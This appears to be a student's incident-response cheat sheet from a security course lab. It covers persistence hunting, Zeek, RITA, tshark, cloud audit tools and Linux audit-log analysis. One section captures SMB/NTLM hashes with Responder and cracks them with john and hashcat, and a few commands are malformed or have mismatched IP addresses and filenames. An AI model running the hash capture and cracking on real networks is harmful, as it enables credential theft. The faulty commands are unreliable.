@{LogName=’Microsoft-Windows-AppLocker/EXE and DLL’; Id=8002, 8004;
StartTime=$start;} | Select-Object TimeCreated, Id, Message, ProcessId,
Userid | ConvertTo-Html | Out-File C:\temp\event-report.html</p>
<p>Start-Process C:\temp\event-report.html</p></td>
<td>Substitute mm/dd/yyyy hh:mm:ss with the first observed block event
on the system</td>
</tr>
</tbody>
</table>

## Investigating Persistence 

<table>
<colgroup>
<col style="width: 59%" />
<col style="width: 40%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>Launch powershell with admin rights</p>
<p>Get-LocalUser</p></td>
<td>Look for any strange user</td>
</tr>
<tr>
<td><p>Launch powershell with admin rights</p>
<p>Get-WinEvent -FilterHashtable @{Logname=’Security’; ID=4720} |
Select-Object -first 1 | Format-List -property
timecreated,message</p></td>
<td>Look for newly created service persistence</td>
</tr>
<tr>
<td><p>Launch powershell with admin rights</p>
<p>Get-WmiObject -Namespace root\Subscription -Class
CommandLineEventConsumer</p></td>
<td>Look for WMIC event persistence</td>
</tr>
<tr>
<td><p>C:\Users\xx\AppData\Roaming\Microsoft\Windows\Start
Menu\Programs\Startup</p>
<p>C:\ProgramData\Microsoft\Windows\Start Menu\Programs\Startup</p></td>
<td>Look for LNK files persistence</td>
</tr>
<tr>
<td><p>Run with admin rights</p>
<p>C:\Tools\Sysinternals\Autoruns64.exe</p>
<p>View hidden Windows built-in programs by Options &gt; untick Hide
Microsoft Entries</p></td>
<td><p>ASEP = Autostart Extensibility Points = Autostart locations</p>
<p>White lines = ASEP present and program is signed</p>
<p>Red Lines = ASEP does not have a publisher name entry or publisher
not verified</p>
<p>Yellow lines = ASEP exists but corresponding EXE is not found or not
known</p>
<p>Look at Red Lines + weird folder location</p></td>
</tr>
</tbody>
</table>

## Responder

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>cd /opt/responder/</p>
<p>sudo ./Responder.py -I eth0</p>
<p>After a while, CTRL + C</p></td>
<td>Start responder</td>
</tr>
<tr>
<td><p>cd /opt/responder/logs</p>
<p>cat SMB* &gt; ~/hashes.txt</p>
<p>john ~/hashes.txt /usr/share/wordlists/password.txt</p>
<p>OR</p>
<p>hashcat ~/hashes.txt --identify --user hashes.txt</p>
<p>hashcat -a 0 -m 5600 hashes.txt
/usr/share/wordlists/password.txt</p></td>
<td><p>Crack passwords</p>
<p>If -m 5600 doesn’t work, try -m 27100</p>
<p>If not just use john, easiest</p></td>
</tr>
</tbody>
</table>

## RITA

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>mkdir netedgelogs</p>
<p>cd netedgelogs</p>
<p>zeek -Cr ../file.pcap</p>
<p>./rita.sh import -l ~/labs/RITA/logs -d netedgelogs</p>
<p>./rita.sh view netedge</p></td>
<td>Zeek a pcap, then rita import it</td>
</tr>
<tr>
<td><p><strong>Possible C2 connection</strong></p>
<ol type="1">
<li><p>Combination of</p></li>
</ol>
<p>Internal IP to External IP</p>
<p>medium to high amount of connection count, medium to high amount of
total bytes</p>
<p>weird port optional</p></td>
<td>Things to look out for in RITA</td>
</tr>
<tr>
<td><p><strong>Step 1) Modify RITA config to whitelist
hosts</strong></p>
<p>sudo gedit /opt/rita/config.hjson</p>
<p>To exclude known good hosts, add x.x.x.x/24 or /32 into
never_included_subnets section</p>
<p>cd /opt/rita</p>
<p><strong>Step 2) Stop RITA and delete RITA database</strong></p>
<p>./rita.sh delete netedge</p>
<p><strong>Step 3) Reimport logs again then start RITA</strong></p>
<p>./rita.sh import -l ~/labs/RITA/netedgelogs/ -d netedge</p>
<p>./rita.sh view netedge</p></td>
<td>Exclude known good hosts</td>
</tr>
<tr>
<td><p><strong>Step 1) Modify config.hjson file</strong></p>
<p>cd /opt/rita</p>
<p>sudo gedit config.hjson</p>
<p>In online_feeds, add in the threat intel feed URL</p>
<p>online_feeds: [“http://malware.com/threatfeed”]</p>
<p><strong>Step 2) Delete and import RITA database</strong></p>
<p>cd /opt/rita</p>
<p>./rita.sh delete netedge</p>
<p>./rita.sh import -l ~/labs/RITA/netedgelogs/ -d netedge</p>
<p>./rita.sh view netedge</p></td>
<td><p>Importing threat feed into RITA</p>
<p>After importing threat feed and re-importing RITA database, there
should be a threat Intel column.</p>
<p><img src="media/image1.png"
style="width:0.94408in;height:0.95675in" /></p></td>
</tr>
</tbody>
</table>

## Zeek

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>mkdir logs</p>
<p>cd logs</p>
<p>zeek -Cr ../files.pcap</p></td>
<td>Process pcap into zeek logs</td>
</tr>
<tr>
<td>cat conn.* | zcutter id.orig_h id.orig_p id.resp_h id.resp_p | awk
‘$4 == 222’</td>
<td><p>Pull out logs:</p>
<p>Source IP and source port</p>
<p>Dest IP and dest port</p>
<p>Return only entries where dest port is 222</p>
<p>If want to filter by IP address, use</p>
<p>awk ‘$3 == “172.16.13.123”’</p></td>
</tr>
<tr>
<td>cat http.log | zcutter id.resp_h id.resp_p response_body_len
uri</td>
<td><p>Pull out logs:</p>
<p>Destination IP, Destination port, response body size and URI</p>
<p>Response body size might be useful to roughly indicate the file
size</p></td>
</tr>
<tr>
<td>cat http.log | zcutter id.resp_h uri | awk ‘$1 ==
“143.198.3.13”’</td>
<td><p>Pull out logs:</p>
<p>Destination IP and URI</p>
<p>Where destination IP is 143.193.3.13</p></td>
</tr>
</tbody>
</table>

ts – timestamp

uid – unique ID

id.orig_h – source IP

id.orig_p – source port

id.resp_h – destination IP

id.resp_p – destination port

## tshark

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>mkdir extractedfiles</p>
<p>tshark -nr pcap --export-object http,extractedfiles &gt;
/dev/null</p></td>
<td><p>Export files in HTTP traffic to extractedfiles folder</p>
<p>And suppress output from tshark</p></td>
</tr>
</tbody>
</table>

## CloudMapper Cloud Overview & A bit of VA

CloudMapper needs AWS account with SecurityAdit and
job-function/ViewOnlyAccess privilege

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>cd /opt/cloudmapper</p>
<p>source venv/bin/activate</p>
<p>cat config.json</p>
<p>cat ~/.aws/credentials</p>
<p>python3 cloudmapper.py collect --config config.json</p></td>
<td>Collect data for CloudMapper</td>
</tr>
<tr>
<td><p>ls /opt/cloudmapper/account-data/&lt;profilename&gt;</p>
<p>python3 cloudmapper.py prepare --config config.json</p>
<p>python3 cloudmapper.py webserver</p>
<p>Launch browser and access http://127.0.0.1:8000</p></td>
<td>After Collect Data for CloudMapper, process data for CloudMapper,
then view it in webserver</td>
</tr>
<tr>
<td><img src="media/image2.png"
style="width:2.75332in;height:1.88273in" /></td>
<td><p><strong>CloudMapper Web tips</strong></p>
<p>VPS = Virtual Private server = EC2 stuff</p>
<p>VPC = Virtual Private Cloud = Subnets</p>
<p>Availability regions = us-west-1a, 1c</p>
<p>VPS details might reveal credentials stored in tags, slowly
look!</p></td>
</tr>
<tr>
<td><p>python3 cloudmapper.py report --config config.json --accounts
falsimentis</p>
<p>firefox web/account-data/report.html</p></td>
<td>After Collect Data for CloudMapper, generate CloudMapper Assessment
Report</td>
</tr>
<tr>
<td><img src="media/image3.png"
style="width:2.4889in;height:2.71178in" /></td>
<td><p><strong>CloudMapper Report tips</strong></p>
<p>Look at Links to findings section, look for severity</p></td>
</tr>
</tbody>
</table>

## ScoutSuite Cloud Vuln Scanner

<table>
<colgroup>
<col style="width: 52%" />
<col style="width: 47%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Tips</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td><p>firefox
/home/sec504/labs/scoutsuite-report/aws-912182608192.html</p>
<p><img src="media/image4.png"
style="width:1.67229in;height:1.84529in" /></p>
<p><img src="media/image5.png"
style="width:3.15126in;height:0.70839in" /></p>
<p><img src="media/image6.png"
style="width:3.04523in;height:1.67376in" /></p></td>
<td><p>Workflow could be:</p>
<p>Dashboard &gt; click specific Service</p>
<p>In specific Service dashboard, expand for overview first &gt; then
click ON the vulnerability finding</p>
<p>Vulnerability finding will reveal which instance the vulnerability
applies to</p></td>
</tr>
<tr>
<td>tail -n +2 scoutsuite_results_aws-912182608192.js | jq '.' |
more</td>
<td><p>ScoutSuite also has .js reports</p>
<p>This command views ALL content in the JS report</p></td>
</tr>
<tr>
<td>tail -n +2 scoutsuite_results_aws-912182608192.js | jq
'.services.ec2.regions[].vpcs[].instances[] | .name, .Tags'</td>
<td>View all tags in the .services.ec2.regions[].vpcs[].instances[]
array</td>
</tr>
<tr>
<td>for d in scoutsuite_results_aws-* ;do tail $d -n +2 | jq -r
'.services.ec2.regions[].volumes[] | select(.Encrypted == false) | .arn'
&gt;&gt; ec2-ebs-volume-not-encrypted.txt; done</td>
<td>Find all ec2 ebs volumes unencrypted</td>
</tr>
<tr>
<td>for d in scoutsuite_results_aws-* ;do tail $d -n +2 | jq -r
'.services.ec2.regions[].snapshots[] | select(.encrypted == false) |
.arn' &gt;&gt; ec2-ebs-snapshot-not-encrypted.txt; done</td>
<td>Find all ec2 ebs snapshots unencrypted</td>
</tr>
</tbody>
</table>

## VPC Flow Logs Analysis

<table>
<colgroup>
<col style="width: 36%" />
<col style="width: 63%" />
</colgroup>
<thead>
<tr>
<th>zcat vpcflowlogs.gzip | head -4</th>
<th>Zcat cats gzip files</th>
</tr>
</thead>
<tbody>
<tr>
<td>zcat /logs/*.log.gz | wc -l</td>
<td><p>Perform a line count across the data of all extracted files.</p>
<p>Subtract 1 for each log file to account for the header rows.</p>
<p>So if got 20 files, subtract 20 from the wc -l output</p></td>
</tr>
<tr>
<td>ls /logs | wc -l</td>
<td>Counts the number of files in /logs folder</td>
</tr>
<tr>
<td>zgrep --no-filename <em>&lt;grep content&gt;</em> /logs/*.log.gz
&gt; /logs/attacker-flows.log</td>
<td><p>Zgrep greps gzip files</p>
<p>Then output to a .log file.</p></td>
</tr>
<tr>
<td>sort -nk 15 /logs/attacker-flows.log | head -1</td>
<td>Sort flow records based on column 15, the “Start” column holding the
Unix timestamp when the first packet of the flow was received</td>
</tr>
<tr>
<td>date -d @&lt;unix timestamp&gt;</td>
<td>Decode unix timestamp</td>
</tr>
</tbody>
</table>

## VPC Field Descriptions

<img src="media/image7.png" style="width:6.26806in;height:4.17639in" />

## aureport read Linux Audit Logs

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Description</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>sudo aureport --input audit.log --summary</td>
<td>Look at number of events per event</td>
</tr>
<tr>
<td>sudo aureport --input audit.log --summary --key</td>
<td>Look at number of events per key activity</td>
</tr>
<tr>
<td>sudo ausearch --input audit.log -k sbin_susp</td>
<td>Look for executables often used by a priv user, suspicious
activity</td>
</tr>
<tr>
<td><p>sudo ausearch --input audit.log -k sbin_susp</p>
<p>-i</p></td>
<td><p>Same as above but -i decodes the hex content in proctitle</p>
<p>Also decodes unix timestamp to human readable format</p></td>
</tr>
<tr>
<td><p>Sudo ausearch --input audit.log -ui 33 -i | grep -oP |
proctitle=.* | sort | uniq -c | sort -n &gt;
all-www-data-processes.txt</p>
<p>gedit www-data-processes.txt</p></td>
<td>Search for ui 33, which is www-data</td>
</tr>
<tr>
<td>Sudo ausearch --input audit.log -ui 33 -i | grep -oP | proctitle=.*
| grep &lt;toolname&gt;</td>
<td>Substitute toolname with rpivot, linpeas, *.sh,</td>
</tr>
</tbody>
</table>

Each record starts with type=, msg=audit, Unix timestamp and Event ID

## Manually Decoding proctitle in Linux aureport audit logs

Some records have proctitle in hex, decode with xxd

**echo -n \<hex\> \| xxd -r -p; echo**

## Sigma Detection with zircolite

zircolite --events audit.log --ruleset rules/alpha_rules_linux.json
–auditd

## Sysmon for Linux

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Description</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>gedit sysmon4linux.log</td>
<td><p>Sysmon logs are normally in XML in syslog</p>
<p>sysmonLogView simplifies this into sysmon4linux.log</p></td>
</tr>
<tr>
<td>find / -name “sysmon4linux.log”</td>
<td>If you don’t know where log is</td>
</tr>
</tbody>
</table>

## Netflow Filtering

<table>
<colgroup>
<col style="width: 50%" />
<col style="width: 50%" />
</colgroup>
<thead>
<tr>
<th><strong>Command</strong></th>
<th><strong>Description</strong></th>
</tr>
</thead>
<tbody>
<tr>
<td>head -1 netflow.txt &gt; netflow-rdp.txt; grep “:3389” netflow.txt |
grep TCP &gt;&gt; netflow-rdp.txt</td>
<td><p>Input first line of netflow.txt into the filtered file</p>
<p>Then input 3389 traffic into the filtered file</p></td>
</tr>
</tbody>
</table>
